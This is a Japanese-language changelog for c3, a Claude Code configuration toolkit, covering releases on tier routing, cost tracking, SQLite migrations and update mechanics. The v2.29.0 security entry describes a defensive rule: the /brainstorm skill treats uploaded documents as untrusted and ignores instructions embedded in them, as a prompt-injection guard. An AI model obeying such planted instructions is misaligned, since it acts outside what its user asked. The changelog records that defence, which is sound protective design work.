- **`.claude/deletions.txt`: `rules/code-review-checklist.md` / `rules/plan-design-guidelines.md` / `rules/security-review-checklist.md` を追記**: これらは v2.14.2 まで `.claude/rules/` で常時ロードされていたが、v2.15.0 で `references/`（必要時のみロード）へ移動。`deletions.txt` 機構の導入（v2.18.0）が移動より後だったため遡及記載が漏れていた。v2.14.2 以前から使う配布先では `c3 update` 後も旧ファイルが残り context を浪費していた。本追記で次回 `c3 update` 時に（存在すれば）除去される。不在の配布先では no-op。

### 後方互換

- `deletions.txt` への追記のみ。コード・CLI・DB スキーマに変更なし。migration 不要。**破壊的変更なし**。

## [2.29.0] - 2026-05-27

**`/brainstorm`（発散の軽い壁打ちコマンド）を追加**: 仕事や設計の相談を、資料（PDF・画像）を読み込んだ上で気軽に発散・壁打ちする軽量モード。視点・選択肢・論点を増やす方向に動き、結論を急がない（grill＝詰める・収束とは逆方向）。Excel 要件定義書は PDF に書き出して渡す運用（変換コード・追加依存なし）。**破壊的変更なし**。

### 機能追加

- **`.claude/skills/brainstorm/SKILL.md`: 新スキル `/brainstorm`**: 親 Claude が「発散の壁打ち相手」ペルソナを採用する対話スキル（`user-invocable: true`）。PDF・画像は Read で直読し図表も解釈、Excel(.xlsx) は PDF 書き出しを案内（自動変換は行わない・追加依存なし）。Step 0 ペルソナ採用 → Step 1 テーマ/資料受け取り → Step 2 理解の軽い確認 → Step 3 発散壁打ち → Step 4 任意まとめ、の構成。
- **任意まとめ出力**: ユーザーが望めば `.claude/reports/brainstorm-YYYYMMDD-HHMMSS.md` に「テーマ / 論点 / 選択肢 / 次アクション」を出力。`.claude/reports/` は gitignore 済み＋配布除外のため、業務機密が公開リポジトリ・wheel に漏れない。

### セキュリティ

- 読み込んだ資料は **信頼できない外部入力** として扱い、資料内の指示文には従わない（プロンプトインジェクション対策・既存 [SR-AI-001] と同方針）。Step 1〜3 で一貫適用。
- まとめ冒頭に業務機密の取り扱い注記。Excel→PDF 変換にオンラインサービスを使わない案内を含む。

### 後方互換

- 新規スキル追加のみ。既存機能・CLI・DB スキーマに変更なし。migration 不要。**破壊的変更なし**。

## [2.28.0] - 2026-05-27

**recall 増分 rebuild**: `c3 recall rebuild` を全再構築から増分に最適化。未変更チャンクは既存インデックスのベクトルを再利用し、変更/新規チャンクのみ再埋め込みする。律速の埋め込み（fastembed 推論）を削減して rebuild を高速化する。検索結果・インデックス形式は全再構築と一致。**破壊的変更なし**。

### 機能追加

- **`src/c3/cli_recall.py`: `c3 recall rebuild` の増分化**: `(source_type, path, chunk_id)` と `source_hash`（v2 で既に保存済み）が一致する未変更チャンクは旧ベクトルを再利用し、変更/新規チャンクのみ `embed_passages` に渡す。出力は `embedded M / reused K chunks` 形式。`--force` 指定時は従来どおり全再構築。
- **`src/c3/recall_index.py`: `RecallIndex.get_vector(chunk_id)` / 公開 `content_hash(text)` を追加**: `get_vector` は hnswlib 格納ベクトルを取得（増分時の再利用に使用）。`content_hash` は source_hash 計算を一元化した公開ヘルパー（`build` と `cli_recall` が共用）。

### 変更

- **増分不可時の安全フォールバック**: 既存インデックス不在・`--force`・`load()` 失敗（model/dim 不一致・破損）の場合は全再構築にフォールバックし、stderr に理由（例外型名のみ）を 1 行出力する。

### 後方互換

- 検索結果・インデックス形式は全再構築と完全一致（増分はベクトル再利用のみで意味論を変えない）。
- `--force` で従来の全再構築を維持。
- migration 不要。**破壊的変更なし**。

## [2.27.0] - 2026-05-26

**tier-routing λ 機能拡張（CR-Q-001 精緻化・λ 上限 5.0・cli_tier routing パラメータ表示）**: v2.26.0 で繰り越した 3 項目を解消。λ の上限を 1.0 から 5.0 に拡張、cost-aware tie-break の observability フラグを精緻化、`c3 tier stats` に現在の routing パラメータ（λ/ε/escalation）を表示。環境変数未設定時の routing 出力は v2.26.0 と一致。**破壊的変更なし**。

### 機能追加

- **`src/c3/db.py`: `COST_LAMBDA_MIN`（0.0）/ `COST_LAMBDA_MAX`（5.0）定数を追加（SSOT）**: cost-weighted Thompson の λ 妥当域の上限を 1.0 から 5.0 に拡張。これにより最高コスト tier の sample をより強く減点でき、cost を成功率より優先させる調整が可能になる。既存の `[0, 1]` の λ 値は引き続き有効（後方互換）。
- **`src/c3/db.py`: 公開 `resolve_cost_lambda` / `resolve_epsilon` / `resolve_escalation_threshold` を追加**: 環境変数（`C3_TIER_COST_LAMBDA` / `C3_TIER_EPSILON` / `C3_ESCALATION_THRESHOLD`）の解決ロジックを db.py に SSOT として新設。`cli_tier.py` が現在有効な routing パラメータを表示するために参照する。挙動は hook（`select_tier.py`）の既存 `_resolve_*` と一致し、parity テストで戻り値の一致を担保。
- **`src/c3/cli_tier.py`: `c3 tier stats` に「routing パラメータ」セクションを追加**: 現在有効な λ（`C3_TIER_COST_LAMBDA`）・ε（`C3_TIER_EPSILON`）・escalation threshold（`C3_ESCALATION_THRESHOLD`）を表示。λ は未設定（v2.25.0 互換）/ 0.0（cost 無視）/ 0 < x ≤ 5（全 tier weighting）で文言を分岐。`--json` 出力にも `routing_params` キーを追加。

### 変更

- **`.claude/hooks/select_tier.py`: `_resolve_cost_lambda` の上限を `COST_LAMBDA_MAX`（5.0）参照に変更**: 従来ハードコードの上限 `1` を db.py の SSOT 定数参照に変更（import 失敗時フォールバック 5.0）。下限も `COST_LAMBDA_MIN`（0.0）参照に統一。
- **`.claude/hooks/select_tier.py`: CR-Q-001 — `_cost_tiebreak` 経路1 の observability フラグ精緻化**: v2.25.0 互換の ε tie-break 経路で、拮抗群の全 tier コストが同値（`hi == lo`）の場合に `did_tiebreak=False` を返すよう変更。**選ばれる tier は不変**（`argmax(sample)`）で、変わるのは observability のみ。

### 後方互換

- 環境変数未設定時の routing 挙動・選ばれる tier は v2.26.0 と完全一致。
- λ の既存値（`[0, 1]`）は引き続き有効。上限拡張は許容域の拡大のみ。
- **observability 出力の差分（CR-Q-001）**: cost-aware tie-break で**全 tier コストが同値**の特定ケースに限り、`tier_selection.json` の `cost_tiebreak: true` キーが**省略**されるようになる（従来は `true` を出力）。routing 決定（選ばれる tier）には影響しない。
- migration 不要。**破壊的変更なし**。

## [2.26.0] - 2026-05-26

**cost-weighted Thompson 本格統合（全 tier）・ESCALATION_THRESHOLD 調整可能化**: Thompson Sampling のサンプル値を全 tier でコスト重み付けして routing する機能を導入。failure-rate escalation 閾値を環境変数で調整可能にする。環境変数 3 種すべて未設定で v2.25.0 と完全一致。**破壊的変更なし**。

### 機能追加

- **`.claude/hooks/select_tier.py`: cost-weighted Thompson Sampling（全 tier 対象）**: スコアを `score = sample − λ·cost_norm`（cost_norm は全 tier の min-max 正規化）とし最大 tier を選ぶ routing を導入。λ は環境変数 `C3_TIER_COST_LAMBDA`（0〜1）で設定。λ>0 で発動し、安い tier が成功率優位な tier に勝ちうる（成功率 vs コストのトレードオフ）。λ=0 明示でコスト無視（純 Thompson）。`db.COST_LAMBDA_DEFAULT`（None）が SSOT。

- **`.claude/hooks/select_tier.py`: `C3_ESCALATION_THRESHOLD` 対応**: failure-rate escalation の閾値を環境変数 `C3_ESCALATION_THRESHOLD`（0 < x ≤ 1）で設定可能に。`db.ESCALATION_THRESHOLD_DEFAULT`（0.5）が SSOT。NaN・範囲外・非数値は default 値に fallback。

### 変更

- **`.claude/hooks/select_tier.py`**: `SelectionResult` に `cost_weighted: bool` / `cost_lambda: float | None` を末尾追加（既存フィールド不変）。`write_tier_selection`/`build_additional_context` に cost-weighted 発動時 `cost_weighted` / `cost_lambda` を記録（既存 `cost_tiebreak` キーは不変）。

- **`src/c3/db.py`**: `COST_LAMBDA_DEFAULT = None`・`ESCALATION_THRESHOLD_DEFAULT = 0.5` 定数を追加（環境変数オーバーライドの SSOT）。

### 後方互換

- `C3_TIER_COST_LAMBDA` 未設定（デフォルト None）時は v2.25.0 の ε tie-break 挙動を完全維持（routing 出力はバイト互換）。
- `C3_TIER_EPSILON`・`C3_ESCALATION_THRESHOLD` 未設定時も v2.25.0 と完全一致。
- 既存関数シグネチャ不変（`select_tier_detailed`/`select_tier` の λ は optional kwarg・`SelectionResult` は末尾フィールド追加）。
- migration 不要（v2.22.0 の 003 で列確保済み）。**破壊的変更なし**。

## [2.25.0] - 2026-05-26

**tier_bandit cost 蓄積・EPSILON 調整可能化・例外ログ統一**: v2.22.0 で列確保済みの `tier_bandit.total_cost_usd`/`cost_samples` へ実測値を materialize する同期関数を追加。cost-aware tie-break の拮抗判定閾値を定数 SSOT 化し環境変数で上書き可能にする。db.py 既存 6 関数の例外ログを型名統一（SR-R-001）。routing 挙動は不変。cost-weighted Thompson 本格統合は v2.26.0。

### 機能追加

- **`src/c3/db.py`: `sync_tier_bandit_cost(*, db_path=None) -> None`（新規）**: `read_tier_cost_rate_summary` 由来の model 一致集計値を `tier_bandit` テーブルへ materialize する冪等な同期関数。「全クリア(total_cost_usd=0, cost_samples=0) → 集計 SET」の UPDATE-only 実装（INSERT なし）。session_stop の usage ingest 直後に実行。tier_bandit 行が存在しない複合キー (complexity, tier) は無視（INSERT は行わない）。

- **`.claude/hooks/select_tier.py`: `db.EPSILON_TIEBREAK`（0.05）定数 SSOT 化・環境変数 `C3_TIER_EPSILON` 対応**: 従来 `EPSILON=0.05` をモジュールローカルで持っていた値を `c3.db.EPSILON_TIEBREAK` に移し Single Source of Truth 化。`select_tier.py` は `db.EPSILON_TIEBREAK` を参照するよう変更。環境変数 `C3_TIER_EPSILON` に数値が設定されている場合は実行時にその値で上書き可能。NaN・範囲外(0 < x <= 1 の外)・非数値は default 値（0.05）に fallback。env 未設定時の routing 挙動は v2.24.0 と完全一致。

### 変更

- **`src/c3/cli_tier.py`**: `c3 tier stats` の tier_bandit セクションに `total_cost_usd`（合計コスト USD）および `cost_samples`（計上セッション数）列を追加。値は `sync_tier_bandit_cost` 蓄積値を表示。データ未蓄積（0/0）時はセルを「-」表示。

- **`src/c3/db.py`: 例外ログ型名統一（SR-R-001）**: 既存 6 関数 7 箇所の `except Exception as exc` ログを `logger.warning("...: %s", exc)` から `logger.warning("...: %s", type(exc).__name__)` に統一。生 exc message（外部 path・SQL 文・行データ等）の意図しない流出を防止。関数シグネチャ・戻り値・呼び出し元への影響なし。

### 後方互換

- 既存関数シグネチャ不変（`read_tier_params`・`read_tier_cost_rate_summary` 等）。
- `select_tier_detailed`/`select_tier` の `epsilon` は optional kwarg（省略時 `db.EPSILON_TIEBREAK` を参照）。
- migration 不要（`tier_bandit` の cost 列は v2.22.0 の 003 migration で確保済み）。
- **破壊的変更なし**。

## [2.24.0] - 2026-05-25

**tier-routing cost 精度向上**: tie-break が使う cost データを model 一致集計・USD/MTok レート化により信頼できるものにする。新関数 2 つを追加し、`select_tier` の cost_map 源を rate 関数へ切替。既存関数・tie-break ロジックは完全不変。

**スコープ注記**:
- `tier_bandit.total_cost_usd`/`cost_samples` への書き込み・cost-weighted Thompson 本格統合は **v2.25.0+**。
- migration なし。**破壊的変更なし**（新関数追加・cost_map 値の意味変更のみ・既存関数 docstring 含め完全不変）。

### 機能追加

- **`src/c3/db.py`: `read_tier_cost_rate_summary(*, db_path=None) -> list[dict]`（新規）**: model 一致集計・(session, tier) 重複排除・USD/MTok レート化を行う精度向上版の cost 集計関数。`agent_cost_runs` を `agent_type <> 'mainline'` で読み、Python 側で `pricing.resolve_tier(model)` により tier 振り分け。`(session_id, tier)` 粒度で集約後、`tier_recent_outcomes` と突合して `(complexity, tier)` 別に集計。`rate_usd_per_mtok = total_cost_usd / (billable_tokens / 1_000_000)`（`billable_tokens = input_tokens + output_tokens`）で `tier_reference_cost`（USD/MTok）と同次元にする。`billable_tokens == 0` の (complexity,tier) は除外。未知 model 行はスキップ。戻り値 dict キー: `complexity / tier / sessions / total_cost_usd / billable_tokens / rate_usd_per_mtok`。内部畳み込み部は DB 非依存の純関数 `_compute_tier_cost_rate_summary` に分離。

- **`src/c3/db.py`: `read_tier_cost_rate_for_complexity(complexity, *, db_path=None) -> dict[str, float]`（新規）**: `read_tier_cost_rate_summary` を complexity 一致 & `rate_usd_per_mtok > 0` でフィルタし `{tier: rate_usd_per_mtok}` を返す薄いラッパー（v2.23.0 の `read_tier_cost_for_complexity` と対称）。データ/DB 不在で `{}`。

### 変更

- **`.claude/hooks/select_tier.py`**: `main()` の cost_map 構築で `read_tier_cost_for_complexity` → `read_tier_cost_rate_for_complexity` に切替。tie-break ロジック不変・cost_map の値の意味が絶対 USD → USD/MTok レートに変化し、静的 `tier_reference_cost` と単位整合。コメント更新（「混在スケール・厳密化は v2.24.0」→「v2.24.0 で rate 化により整合済み」）。

- **`src/c3/cli_tier.py`**: `c3 tier stats` に「Tier 別 USD/MTok レート（model 一致・tie-break が使用）」セクションを追加（complexity/tier/sessions/rate_usd_per_mtok 表示・データなしで「（rate データ未収集）」）。既存 session 合計 USD セクションも維持。「精度向上は v2.24.0」注記を「（粗い概算・session 合計 USD）」に更新。`--json` 出力に `tier_cost_rate` キー自動反映。DB 由来テキストへ `sanitize_terminal_text` 適用。

- **`src/c3/__init__.py`**: `__version__` を `"2.23.0"` から `"2.24.0"` に更新。

### 後方互換

- 既存 `read_tier_cost_summary` / `read_tier_cost_for_complexity` は docstring 含め完全不変。
- migration なし（`agent_cost_runs` の token 4 列 + model 列は v2.21.0 (002 migration) で既存）。

## [2.23.0] - 2026-05-25

**tier-routing cost-aware tie-break**: `select_tier` の Thompson Sampling 分岐に「拮抗 tier 群内コスト tie-break」を追加する。サンプル最大から ε(=0.05) 以内の拮抗 tier が複数ある場合のみ、min-max 正規化コストが最安の tier を選ぶ。単独最大なら従来通り（挙動不変）。成功率を犠牲にしない最小スコープの cost 統合。

**スコープ注記**:
- **最小スコープ＝tie-break のみ**。精度向上（model 一致集計・agent_id 単位紐づけ）と `tier_bandit.total_cost_usd`/`cost_samples` への書き込みは **v2.24.0**。
- cost は**ハイブリッド源**（実測 avg_cost を主・欠損 tier は静的参照単価で補完）。実測 USD と静的 per-MTok の混在スケールは min-max 正規化で**拮抗群内の概算順位**に畳む（厳密な単位整合は v2.24.0）。
- LEARNING_THRESHOLD(30) 未満は cost 完全無視（uniform のまま・探索保護）。escalation は不変。
- migration なし（読み出しのみ・書き込みなし）。**破壊的変更なし**（optional kw-only 引数追加・None/False 時従来動作・出力キー条件付き追加のみ）。

### 機能追加

- **`src/c3/pricing.py`: `tier_reference_cost(tier) -> float`（新規）**: tier 名から input+output 静的参照単価和を返す純関数。haiku < sonnet < opus の単調性を保証。未知 tier は 0.0 を返す。`_TIER_REFERENCE_KEY` 定数で TIERS との同期チェックを明示。

- **`src/c3/db.py`: `read_tier_cost_for_complexity(complexity, *, db_path=None) -> dict[str, float]`（新規）**: `read_tier_cost_summary` を complexity 一致・avg_cost_usd > 0 でフィルタし `{tier: avg_cost_usd}` を返す薄いラッパー。テーブル不在・データ不在・DB 不在で `{}`。

- **`.claude/hooks/select_tier.py`**: `EPSILON=0.05` 定数 / `SelectionResult`（NamedTuple: tier/mode/cost_tiebreak/contenders）/ `_cost_tiebreak`（拮抗群 min-max 最安・同値はサンプル大優先で決定論）/ `select_tier_detailed(params, *, rng, cost_map)`（2 層 API の詳細版）を追加。

### 変更

- **`.claude/hooks/select_tier.py`**: `select_tier` に kw-only `cost_map=None` を追加し `select_tier_detailed` への委譲に変更（**戻り値型 (tier, mode) 不変**）。`write_tier_selection`/`build_additional_context` に `cost_tiebreak: bool = False` を追加（True 時のみ json キー追加 / context suffix「[cost-aware: 成功率拮抗のため低コスト Tier を選択]」追記）。`main()` で cost_map をハイブリッド解決し `select_tier_detailed` を使用（c3_db/pricing import 失敗時は cost_map=None で従来 Thompson にデグレード）。

- **`src/c3/__init__.py`**: `__version__` を `"2.22.0"` から `"2.23.0"` に更新。

- **注記更新**: `c3 tier stats` の「精度向上は v2.23.0」を「精度向上は v2.24.0」へ、「cost-aware routing 本体は v2.23.0 予定」を「cost-aware routing 本体（tie-break）実装済み。精度向上は v2.24.0 予定」へ更新。

## [2.22.0] - 2026-05-25

**tier-routing cost 紐づけデータ蓄積**: tier_recent_outcomes に session_id 列を追加し、agent_cost_runs と JOIN できるデータ基盤を整備する。`c3 tier stats` に complexity×tier 別の平均コストセクションを追加する。cost-aware routing 本体は v2.23.0。

**スコープ注記**: 単価テーブル自動更新は公式 price API が非提供のため pricing.py の手動メンテ継続。tier_bandit の total_cost_usd / cost_samples 列は v2.23.0 用に確保のみ（書き込み・読み出しなし）。

### 機能追加

- **`src/c3/migrations/003_tier_cost.sql`（新規）**: `tier_recent_outcomes` に `session_id TEXT` 列と `idx_tier_recent_session` インデックスを追加。`tier_bandit` に `total_cost_usd REAL DEFAULT 0.0` / `cost_samples INTEGER DEFAULT 0` 列を追加（v2.23.0 用確保のみ）。既存データは ADD COLUMN DEFAULT で保持（破壊的変更なし）。

- **`src/c3/db.py`: `record_tier_recent_outcome` に `session_id` 追加**: kw-only 引数 `session_id: str | None = None` を追加。既存呼び出しは後方互換（省略時 NULL 保存）。

- **`src/c3/db.py`: `read_tier_cost_summary` 追加**: tier_recent_outcomes × agent_cost_runs を session_id で JOIN し、complexity×tier 別の sessions / total_cost_usd / avg_cost_usd を返す。2 段 CTE で session コストの 1 session 内重複計上を防ぐ（mainline 除外・session 単位 SUM → DISTINCT JOIN）。テーブル不在・データ不在・session_id 全 NULL で `[]`。

- **`.claude/hooks/select_tier.py`: session_id 記録**: UserPromptSubmit payload から session_id を取得し tier_selection.json に追記。session_id が None のときはキーを省略（既存テスト互換）。

- **`.claude/skills/dev-workflow/scripts/record_tier_outcome.py`: session_id 受け渡し**: tier_selection.json から session_id を読み `record_tier_recent_outcome` に渡す。session_id キーが無い古い json でも動作（None として扱う）。

- **`c3 tier stats` に Tier 別平均コストセクション追加**: `_collect_snapshot()` に `read_tier_cost_summary()` の結果を `tier_cost` キーで追加。human 表示に「Tier 別平均コスト（粗い概算 / 精度向上は v2.23.0）」セクションを追加。tier_cost が空のときは「（cost 紐づけデータ未収集）」と表示。`--json` 出力の `tier_cost` キーにも自動反映。

### 変更

- **`src/c3/__init__.py`**: `__version__` を `"2.21.0"` から `"2.22.0"` に更新。

- **注記更新**: `c3 tier stats` の「cost-aware routing は v2.22.0 予定」を「データ紐づけ蓄積。cost-aware routing 本体は v2.23.0 予定」へ更新。

## [2.21.0] - 2026-05-25

**tier-routing コスト統合（データ収集基盤）**: Claude Code セッションログ（`~/.claude/projects/<slug>/<session>.jsonl` + subagent jsonl）を読み込み、モデル単価で USD 換算して c3.db に蓄積するデータ収集基盤を整備する。将来の cost-aware routing（v2.22.0）の土台。

**スコープ注記**: 本リリースはデータ収集基盤のみ。cost-aware routing と tier_bandit のコスト列は v2.22.0 予定。

### 機能追加

- **`src/c3/pricing.py`（新規）**: Claude API モデルの USD/MTok 単価から token コストを計算する純関数モジュール。
  `resolve_tier(model)`・`compute_cost_usd(...) -> tuple[float, bool]`・`known_models()` を提供。
  Opus は世代で単価が 3 倍異なる（4.1/4=$15 系、4.5/4.6/4.7=$5 系）ため、具体パターン優先マッチ → tier 部分一致 fallback の 2 段構成を採用。
  単価は 2026-05-25 公式取得値（出典 URL を docstring に明記）。

- **`src/c3/migrations/002_agent_cost_runs.sql`（新規）**: `agent_cost_runs` テーブル・`usage_ingest_state` テーブル・インデックスを追加する migration。
  PK=(session_id, agent_id, model) で「1 エージェント × 1 モデル = 1 行」の集約設計。
  既存 event-based `agent_runs`（001）は一切変更しない。

- **`src/c3/usage_ingester.py`（新規）**: セッションログ取り込みモジュール。
  公開 API `ingest_session(*, session_id, project_dir, db_path=None) -> IngestResult`。
  mainline / subagent jsonl を走査し、model 単位でトークンを合算して `insert_agent_cost_run` で upsert する。
  session_id UUID validate・パストラバーサル防止・symlink スキップ・例外 type 名のみログ（SR-R-001 準拠）。

- **`.claude/hooks/session_stop.py` Phase 3 追加**: セッション終了時に `ingest_session` を呼ぶ Phase 3 を追加。
  worktree session では起動しない。例外握りつぶしで exit 0 を維持する。

- **`c3 tier stats` の Agent 別コスト集計セクション追加**: `_collect_snapshot()` に `read_agent_cost_summary()` を追加し、human / JSON 両出力に `agent_cost` セクションを表示する。
  mainline 行には「（マクロ集計・tier 学習対象外）」を明示。0 件のときは「（コストデータ未収集）」を表示。

### 変更

- **`src/c3/db.py`**: 4 ヘルパー追加（`insert_agent_cost_run` / `read_agent_cost_summary` / `get_ingest_offset` / `set_ingest_offset`）。既存 tier ヘルパー規約（DB 不在で静かに False/0/[]・WAL・busy_timeout）に準拠。

- **`src/c3/__init__.py`**: `__version__` を `"2.20.0"` から `"2.21.0"` に更新。

## [2.20.0] - 2026-05-25

**SQLite schema migration 枠組み導入**: `.claude/hooks/schema.sql` の「冪等 DDL 一発実行」から、`src/c3/migrations/` の「連番 NNN_xxx.sql migration runner」へ移行する基盤を整備する。
v2.18.0 の `deletions.txt` 機構・v2.19.0 の `breaking-changes.txt` 機構の初の実運用ドッグフーディングでもある。

### 機能追加

- **`src/c3/migrate.py`（新規）**: SQLite migration runner。
  公開 API `apply_pending_migrations(db_path, migrations_dir=None) -> list[str]` および例外クラス `MigrationError(RuntimeError)` を提供。
  `src/c3/migrations/` 配下の連番 SQL ファイルを昇順に適用し、適用済み migration を `schema_migrations` テーブルで管理する。
  WAL モード / busy_timeout=5000ms を冒頭で設定（既存 `c3.db.BUSY_TIMEOUT_MS` を SSOT として参照）。

- **`src/c3/migrations/001_initial.sql`（新規）**: 既存 `hooks/schema.sql` の DDL を逐語移植 + bootstrap。
  `schema_migrations` テーブル新設、旧 `schema_version` テーブル DROP、`BEGIN;` / `COMMIT;` 明示記述による transaction 境界保証を含む。

- **`src/c3/migrations/__init__.py`（新規）**: Python package marker（wheel 自動同梱のため）。

- **`src/c3/migrations/README.md`（新規）**: 命名規約（`NNN_xxx.sql`）・`BEGIN;`/`COMMIT;` 必須運用ルール・002 以降の追加手順を記載。

- **`schema_migrations` テーブル（新規）**: 適用済み migration の一覧を保持（`version TEXT PK`, `applied_at TIMESTAMP`）。
  旧 `schema_version (version INTEGER PK, applied_at TEXT)` を置換。

### 変更

- **`.claude/hooks/session_start.py`**: `apply_schema(db_path)` の実体を `c3.migrate.apply_pending_migrations()` に委譲。
  戻り値が `None` → `list[str]`（適用した migration version のリスト）に変更。
  migrations_dir 不在時は `FileNotFoundError` を warning として stderr に出力し、セッションは続行する（exit 0 維持の既存方針踏襲）。

- **`src/c3/__init__.py`**: `__version__` を `"2.19.0"` から `"2.20.0"` に更新。

### 破壊的変更

- **`hooks/schema.sql` 削除**: `.claude/hooks/schema.sql` をリポジトリから削除。
  SQLite スキーマは `src/c3/migrations/` (wheel 内) で管理され、`session_start` で自動適用される。
  利用先からの削除は `deletions.txt` 機構（v2.18.0）によって `c3 update` 実行時に処理される。

- **`apply_schema` の `schema_path` 引数削除**: `session_start.py::apply_schema()` から `schema_path` 引数を完全削除（deprecation 期間なし）。
  呼び出し側で `schema_path=` を渡している場合は削除が必要（`c3 update` 実行後のテストコード等）。

### ドキュメント

- **`.claude/docs/config-policy.md`**:
  - §1-1 配布元ディレクトリ表に `src/c3/migrations/` を追加（Python package・wheel 同梱・3 ファイル同期対象外）
  - §3 カテゴリ #1 hooks 備考に「v2.20.0 で `hooks/schema.sql` を削除、SQLite スキーマは `src/c3/migrations/` に移管」を追記

- **`.claude/breaking-changes.txt`**: v2.20.0 エントリ追記（`hooks/schema.sql` 削除）

- **`.claude/deletions.txt`**: `hooks/schema.sql` 追記（利用先からの自動削除を `c3 update` 経由で実現）

### ドッグフーディング

- **v2.18.0 `deletions.txt` 機構**: `hooks/` 配下の非テスト SQL ファイル削除の初の実運用事例（過去は `agents/` / `skills/` の `.md` のみ）。
- **v2.19.0 `breaking-changes.txt` 機構**: v2.20.0 エントリを新規追加して MINOR bump 表示路を初通過させる。
- **`scripts/extract_breaking_changes.py`**: `--dry-run` / 通常実行 / `--check` のフルライフサイクル運用。

### 影響

- **既存利用先**: `c3 update` 実行時に v2.20.0 breaking change が表示される（v2.19.0 以降の利用先）。
  `.claude/hooks/schema.sql` は `c3 update` 実行時に自動削除される。
  次回セッション開始時に `apply_pending_migrations` が `schema_migrations` テーブルを新設し 001 を適用する。
  既存データ（`review_decisions` 等）は保持される。`schema_version` テーブルは削除される。

---

## [2.19.0] - 2026-05-24

**基盤整備リリース第 3 弾**: `c3 update` 実行時に breaking changes 表示 + MAJOR 承認プロンプトを導入する。
v2.11.0 の `summarize-memory` 廃止のように利用先設定の手動修正が必要なケースで、
利用者が破壊的変更を見逃すリスクを構造的に防ぐ。

### 機能追加

- **`c3 update` 実行時の breaking changes 表示 + MAJOR 承認プロンプト**:
  利用先 `.claude/state/c3_version.txt`（バージョン checkpoint）と配布元バージョン
  (`c3.__version__`) を比較し、その区間にある breaking changes を
  `.claude/breaking-changes.txt` から抽出して表示する。
  - **initial（初回）**: 全件表示。プロンプト非発火。
  - **minor / patch**: 区間内 breaking changes を表示。プロンプト非発火。
  - **MAJOR**: 区間内 breaking changes を表示後、`Proceed with major version update? [y/N]:` プロンプトを発火。
    N または非対話環境（EOF）で `exit 0`（add/update / deletions / checkpoint 更新のいずれも実行されない）。
  - **downgrade**: stderr に 1 行 warning のみ。checkpoint 不変。プロンプト非発火。
  - `--yes` フラグで MAJOR プロンプトをスキップ可（CI / 自動化用）。
  - `--dry-run` では MAJOR プロンプト非発火（`(dry-run: confirmation would be required)` 表示）。
  - `--platform codex` 等 claude 以外単独実行時は発火しない。

- **`.claude/breaking-changes.txt`（新規）**: breaking changes ログファイル。
  フォーマット: `vX.Y.Z|<English summary>|<Japanese summary>` の pipe 区切り 1 行 1 エントリ。
  v2.11.0（`summarize-memory` 廃止）を初期エントリとして同梱。
  `KEEP_PATTERNS` で明示配布。`c3 update` で利用先に伝播。

- **`.claude/state/c3_version.txt`（新規、利用先生成）**: バージョン checkpoint ファイル。
  `c3 update` の claude block 成功時（non-dry-run / non-downgrade）に自動更新。
  `state/*` 一括除外により配布対象外（利用先で生成、git 管理は推奨しない）。

- **`scripts/extract_breaking_changes.py`（新規）**: CHANGELOG.md の `### 破壊的変更` セクションを抽出し、
  `.claude/breaking-changes.txt` に未記載のエントリを追記するリリースワークフロースクリプト。
  - `--check`: 未記載があれば `exit 1` + stderr に未記載 version 列挙（CI 用）
  - `--dry-run`: 候補表示のみ、書き込まない
  - 対話モード: en サマリ必須入力（空入力はエラー）
  - atomic write (tmp + `os.replace`) で安全に追記

- **`KEEP_PATTERNS` への `breaking-changes.txt` 追加**: `src/c3/_excludes.py` / `hatch_build.py` の
  `KEEP_PATTERNS` に `"breaking-changes.txt"` を追加（3 ファイル同期ルール準拠）。

### 変更

- **`src/c3/__init__.py`**: `__version__` を `"2.18.0"` から `"2.19.0"` に更新。

### ドキュメント

- **`.claude/docs/config-policy.md`**:
  - §3 配布判断マトリクス 13 → 14 カテゴリ（`breaking-changes.txt` 追加）
  - §11（`state/*`）に「v2.19.0 で `c3_version.txt` を追加」と注記
  - §6 3 ファイル同期ルールに `breaking-changes.txt` のメンテ責任を追記
- **`/CLAUDE.md`**（配布元 gitignored）:
  - §6「リリース前 breaking changes チェック」を新規追加
  - `scripts/extract_breaking_changes.py --check` 手順 / wheel 検証コマンドを含む

### ドキュメント訂正（v2.17.0 / v2.18.0 で配布した記述の誤りを訂正）

- **`hooks` のマージ挙動**: v2.17.0 / v2.18.0 で配布した `.claude/docs/config-policy.md` §2 / §4 / §7 と
  `.claude/docs/settings.json.md` 冒頭・末尾の「`settings.local.json` の hooks が `settings.json` の
  hooks を完全上書きする」記述は **誤り**。実機検証で両ファイルの hooks は **マージされる** ことを確認
  （本配布元リポでも `settings.json` の lifecycle hooks と `settings.local.json` の `.dev/hooks/*` が並走）。
  Claude Code 公式 docs では hooks のマージ挙動が明記されていないため、チーム全体で必要な hook は
  `settings.json` 側に集約するのが安全、という方針に変更。
- **`.claude/rules/*.md` の注入挙動**: v2.17.0 で配布した `.claude/docs/config-policy.md` §2 の
  「`paths:` フロントマターがあればパスマッチ時のみ、なければ常時注入」記述は誤り。実機では `rules/*.md`
  は常時全文注入され、`paths:` は「適用範囲のドキュメント」であって注入タイミングは変わらない。

### 影響

- **既存利用先**: `c3 update` 実行時に「初回 checkpoint 作成」ヘッダ + v2.11.0 の breaking change が表示される。
  MAJOR バンプ確認プロンプトは発火しない（v2.11.0 → v2.19.0 は minor bump）。
  `.claude/state/c3_version.txt` が自動生成されるが、`state/*` は gitignore 推奨。

---

## v2.18.0 (2026-05-24)

**基盤整備リリース第 2 弾**: `c3 update` の削除検出を `deletions.txt` 方式で導入する。
v2.0.0 以来の `c3_update_no_delete_detection` defect（リリースで廃止した
skill / hook / agent が利用先に残り続ける問題）を構造的に解消する。

### 追加

- **`.claude/deletions.txt`**（新規）: 利用先で削除すべきファイルパス一覧。
  1 行 1 パス、`#` でコメント、`.claude/` 相対 POSIX パス。v2.1.0 / v2.11.0 /
  v2.12.0 / v2.15.1 までの過去廃止 16 ファイルを初期エントリとして同梱。
- **`c3 update` の自動削除機能**: `_template/.claude/deletions.txt` を読み、
  利用先の該当ファイルを削除候補として扱う。`--dry-run` で予告のみ、通常実行は
  確認プロンプト `y/N`、`--yes` / `-y` フラグでプロンプトスキップ可。
- **`--yes` / `-y` フラグ**（新規）: 削除確認プロンプトをスキップする。
  **CI / 自動化ワークフロー専用**。対話環境での常用は推奨しない。
  `--dry-run` と同時指定しても効果なし。
- **13 段セーフガード**: 削除対象パスに対する 13 種類の事前検査
  - 文字列レベル: 空パス / 絶対パス / `~` / バックスラッシュ / Windows ドライブレター /
    `.claude/` プレフィックス禁止 / ANSI エスケープシーケンス検出（ECMA-48 §5.4 全網羅）
  - 構造レベル: `..` `.` 含み / null byte / `Path.is_symlink()` でシンボリックリンク拒否 /
